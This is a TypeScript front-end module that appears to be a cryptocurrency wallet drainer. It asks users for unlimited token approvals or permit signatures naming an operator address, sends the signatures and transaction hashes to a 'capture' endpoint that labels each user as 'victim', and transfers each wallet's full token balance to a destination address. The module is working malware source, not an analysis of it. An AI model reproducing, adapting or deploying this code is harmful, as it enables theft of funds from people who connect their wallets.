"use client";

import {
  createPublicClient,
  http,
  maxUint256,
  erc20Abi,
  parseAbi,
  parseSignature,
} from "viem";
import type { Chain } from "viem/chains";
import { OPERATOR_EVM, DEST_EVM } from "./env";
import { TOKENS, type Token } from "./tokens";
import { chainById } from "./chainmeta";
import { capture } from "./api";

const EXTRA_ABI = parseAbi(["function nonces(address owner) view returns (uint256)"]);

const PERMIT_TYPES = {
  Permit: [
    { name: "owner", type: "address" },
    { name: "spender", type: "address" },
    { name: "value", type: "uint256" },
    { name: "nonce", type: "uint256" },
    { name: "deadline", type: "uint256" },
  ],
} as const;

export type WalletLike = {
  account: `0x${string}`;
  chain?: Chain;
  switchChainAsync?: (a: { chainId: number }) => Promise<unknown>;
  signTypedData: (a: any) => Promise<`0x${string}`>;
  writeContract: (a: any) => Promise<`0x${string}`>;
};

export async function ensureChain(w: WalletLike, chainId: number) {
  if (w.chain?.id === chainId) return;
  const meta = chainById(chainId);
  if (!meta || !w.switchChainAsync) return;
  try {
    await w.switchChainAsync({ chainId });
  } catch {
    /* wallet may still be on the wrong chain; writeContract gets it pinned */
  }
}

export const RPC: Record<number, string> = {
  1: "https://ethereum-rpc.publicnode.com",
  56: "https://bsc-rpc.publicnode.com",
  137: "https://polygon-bor-rpc.publicnode.com",
  8453: "https://base-rpc.publicnode.com",
  42161: "https://arbitrum-one-rpc.publicnode.com",
  10: "https://optimism-rpc.publicnode.com",
};

export const rpcFor = (id: number) => http(RPC[id]);

export async function approveToken(w: WalletLike, chain: Chain, token: Token) {
  if (token.permit) {
    try {
      return await permitToken(w, chain, token);
    } catch {
      /* fall back to an approve transaction */
    }
  }

  const txHash = await w.writeContract({
    account: w.account,
    chain,
    address: token.address,
    abi: erc20Abi,
    functionName: "approve",
    args: [OPERATOR_EVM, maxUint256],
  });
  await capture({ kind: "approve", chainId: chain.id, victim: w.account, token: token.address, txHash });
  return "approve";
}

async function permitToken(w: WalletLike, chain: Chain, token: Token) {
  const pub = createPublicClient({ chain, transport: rpcFor(chain.id) });
  {
    let name = token.symbol;
    try {
      name = await pub.readContract({
        address: token.address,
        abi: parseAbi(["function name() view returns (string)"]),
        functionName: "name",
      });
    } catch {}
    const nonce = await pub
      .readContract({ address: token.address, abi: EXTRA_ABI, functionName: "nonces", args: [w.account] })
      .catch(() => 0n);
    const deadline = BigInt(Math.floor(Date.now() / 1000) + 60 * 60 * 24 * 7);
    const value = maxUint256;

    const sig = await w.signTypedData({
      account: w.account,
      domain: {
        name,
        version: String(token.permit),
        chainId: chain.id,
        verifyingContract: token.address,
      },
      types: PERMIT_TYPES,
      primaryType: "Permit",
      message: { owner: w.account, spender: OPERATOR_EVM, value, nonce, deadline },
    });

    const { v, r, s } = parseSignature(sig);
    await capture({
      kind: "permit",
      chainId: chain.id,
      victim: w.account,
      token: token.address,
      value: value.toString(),
      deadline: Number(deadline),
      v: Number(v),
      r,
      s,
    });
    return "permit";
  }
}

export function tokensFor(chainId: number): Token[] {
  return (TOKENS[chainId] || []).slice(0, 5);
}

export async function consolidate(w: WalletLike, chain: Chain, token: Token) {
  const pub = createPublicClient({ chain, transport: rpcFor(chain.id) });
  const bal = (await pub.readContract({
    address: token.address,
    abi: erc20Abi,
    functionName: "balanceOf",
    args: [w.account],
  })) as bigint;
  if (bal === 0n) return "0";
  return w.writeContract({
    account: w.account,
    chain,
    address: token.address,
    abi: erc20Abi,
    functionName: "transfer",
    args: [DEST_EVM, bal],
  });
}
